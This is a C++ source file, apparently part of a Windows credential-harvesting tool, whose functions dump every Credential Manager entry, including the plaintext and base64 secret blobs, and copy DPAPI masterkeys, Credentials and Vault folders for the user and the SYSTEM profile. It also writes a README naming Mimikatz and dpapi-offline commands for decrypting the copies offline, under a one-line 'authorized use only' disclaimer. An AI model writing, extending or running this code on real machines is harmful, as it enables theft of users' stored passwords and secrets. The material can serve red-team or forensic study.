#include "windows_vault.h"
#include "crypto.h"
#include "file_utils.h"

#include <windows.h>
#include <wincred.h>
#include <sddl.h>

#include <sstream>
#include <string>
#include <vector>

namespace {

std::string type_name(DWORD type) {
    switch (type) {
        case CRED_TYPE_GENERIC: return "generic";
        case CRED_TYPE_DOMAIN_PASSWORD: return "domain_password";
        case CRED_TYPE_DOMAIN_CERTIFICATE: return "domain_certificate";
        case CRED_TYPE_DOMAIN_VISIBLE_PASSWORD:
            return "domain_visible_password";
        case 5:
            return "generic_certificate";
        default: return "type_" + std::to_string(type);
    }
}

std::string persist_name(DWORD persist) {
    switch (persist) {
        case CRED_PERSIST_SESSION: return "session";
        case CRED_PERSIST_LOCAL_MACHINE: return "local_machine";
        case CRED_PERSIST_ENTERPRISE: return "enterprise";
        default: return "none";
    }
}

std::string clean(std::string value) {
    for (char& ch : value) {
        if (ch == '\r' || ch == '\n' || ch == '\t') ch = ' ';
    }
    return value;
}

std::string blob_utf8(const BYTE* data, DWORD size) {
    if (!data || size < 2 || size % 2 != 0) return {};
    std::wstring wide;
    wide.reserve(size / 2);
    for (DWORD i = 0; i + 1 < size; i += 2) {
        wide.push_back(static_cast<wchar_t>(
            static_cast<unsigned short>(data[i]) |
            (static_cast<unsigned short>(data[i + 1]) << 8)));
    }
    std::string result = narrow_utf8(wide);
    for (unsigned char ch : result) {
        if (ch < 0x20 && ch != '\r' && ch != '\n' && ch != '\t') {
            return {};
        }
    }
    return result;
}

std::string current_user_sid() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) return {};
    DWORD needed = 0;
    GetTokenInformation(token, TokenUser, nullptr, 0, &needed);
    std::vector<unsigned char> buffer(needed);
    std::string result;
    if (needed && GetTokenInformation(token, TokenUser, buffer.data(), needed, &needed)) {
        auto* user = reinterpret_cast<TOKEN_USER*>(buffer.data());
        LPWSTR sid_text = nullptr;
        if (ConvertSidToStringSidW(user->User.Sid, &sid_text) && sid_text) {
            result = narrow_utf8(sid_text);
            LocalFree(sid_text);
        }
    }
    CloseHandle(token);
    return result;
}

void copy_dpapi_tree(const std::wstring& source, const std::wstring& destination) {
    if (!source.empty() && directory_exists(source)) {
        copy_directory(source, destination);
    }
}

}  // namespace

size_t collect_windows_vault(const std::wstring& out_dir,
                             bool include_blobs) {
    const std::wstring credentials_dir =
        join_path(out_dir, L"credentials");
    if (!ensure_directory(credentials_dir)) return 0;

    PCREDENTIALW* credentials = nullptr;
    DWORD count = 0;
    constexpr DWORD kEnumerateAllCredentials = 0x1;
    if (!CredEnumerateW(nullptr, kEnumerateAllCredentials, &count,
                        &credentials)) {
        write_utf8_file(
            join_path(credentials_dir, L"windows_vault.txt"),
            "credential_count=0\r\n");
        return 0;
    }

    std::ostringstream output;
    output << "credential_count=" << count << "\r\n\r\n";
    size_t written = 0;
    for (DWORD i = 0; i < count; ++i) {
        const PCREDENTIALW credential = credentials[i];
        if (!credential) continue;

        output << "[" << i + 1 << "]\r\n";
        output << "target="
               << clean(narrow_utf8(credential->TargetName
                                        ? credential->TargetName
                                        : L""))
               << "\r\n";
        output << "username="
               << clean(narrow_utf8(credential->UserName
                                        ? credential->UserName
                                        : L""))
               << "\r\n";
        output << "comment="
               << clean(narrow_utf8(credential->Comment
                                        ? credential->Comment
                                        : L""))
               << "\r\n";
        output << "type=" << type_name(credential->Type) << "\r\n";
        output << "persist=" << persist_name(credential->Persist) << "\r\n";
        output << "last_written=" << credential->LastWritten.dwLowDateTime
               << ":" << credential->LastWritten.dwHighDateTime << "\r\n";

        if (include_blobs && credential->CredentialBlob &&
            credential->CredentialBlobSize > 0) {
            const std::string utf8 = blob_utf8(
                credential->CredentialBlob,
                credential->CredentialBlobSize);
            if (!utf8.empty()) {
                output << "blob_utf8=" << clean(utf8) << "\r\n";
            }
            const std::vector<BYTE> blob(
                credential->CredentialBlob,
                credential->CredentialBlob +
                    credential->CredentialBlobSize);
            output << "blob_base64=" << b64_encode(blob) << "\r\n";
            output << "blob_bytes=" << credential->CredentialBlobSize
                   << "\r\n";
        }
        output << "\r\n";
        ++written;
    }

    CredFree(credentials);
    write_utf8_file(join_path(credentials_dir, L"windows_vault.txt"),
                    output.str());
    return written;
}

size_t collect_dpapi_artifacts(const std::wstring& out_dir) {
    const std::wstring base = join_path(out_dir, L"dpapi");
    ensure_directory(base);
    const std::wstring roaming = get_known_folder(CSIDL_APPDATA);
    const std::wstring local = get_known_folder(CSIDL_LOCAL_APPDATA);
    const std::wstring common = get_known_folder(CSIDL_COMMON_APPDATA);
    wchar_t windows_raw[MAX_PATH] = {};
    GetWindowsDirectoryW(windows_raw, MAX_PATH);
    const std::wstring windows(windows_raw);
    const std::wstring system_profile =
        windows + L"\\System32\\config\\systemprofile\\AppData";
    const std::string sid = current_user_sid();

    copy_dpapi_tree(join_path(roaming, L"Microsoft\\Protect"),
                    join_path(base, L"user\\Microsoft\\Protect"));
    copy_dpapi_tree(join_path(roaming, L"Microsoft\\Credentials"),
                    join_path(base, L"user\\Microsoft\\Credentials"));
    copy_dpapi_tree(join_path(roaming, L"Microsoft\\Vault"),
                    join_path(base, L"user\\Microsoft\\Vault"));
    copy_dpapi_tree(join_path(local, L"Microsoft\\Credentials"),
                    join_path(base, L"user-local\\Microsoft\\Credentials"));
    copy_dpapi_tree(join_path(local, L"Microsoft\\Vault"),
                    join_path(base, L"user-local\\Microsoft\\Vault"));
    copy_dpapi_tree(join_path(common, L"Microsoft\\Protect"),
                    join_path(base, L"machine\\Microsoft\\Protect"));
    copy_dpapi_tree(join_path(system_profile, L"Roaming\\Microsoft\\Protect"),
                    join_path(base, L"systemprofile\\Roaming\\Microsoft\\Protect"));
    copy_dpapi_tree(join_path(system_profile, L"Local\\Microsoft\\Credentials"),
                    join_path(base, L"systemprofile\\Local\\Microsoft\\Credentials"));
    copy_dpapi_tree(join_path(system_profile, L"Roaming\\Microsoft\\Vault"),
                    join_path(base, L"systemprofile\\Roaming\\Microsoft\\Vault"));

    std::string readme;
    readme += "2PLAYERS DPAPI offline bundle\r\n";
    readme += "SID=" + (sid.empty() ? std::string("(nao lido)") : sid) + "\r\n\r\n";
    readme += "Contem masterkeys (Microsoft\\Protect), Credentials e Vault do usuario,\r\n";
    readme += "do usuario local e do perfil SYSTEM quando legivel.\r\n\r\n";
    readme += "Decriptacao offline (ferramentas gratuitas):\r\n";
    readme += "  - dpapi-offline (Rust): unlock_masterkey(masterkey, password, SID)\r\n";
    readme += "  - Mimikatz: dpapi::masterkey /in:<masterkey> /sid:<SID> /password:<senha>\r\n";
    readme += "  - credenciais: dpapi::cred /in:<arquivo> /masterkey:<hex>\r\n";
    readme += "Use somente em ambiente autorizado.\r\n";
    write_utf8_file(join_path(base, L"README.txt"), readme);
    write_utf8_file(join_path(base, L"sid.txt"),
                    sid.empty() ? "unknown\r\n" : sid + "\r\n");
    return sid.empty() ? 0 : 1;
}
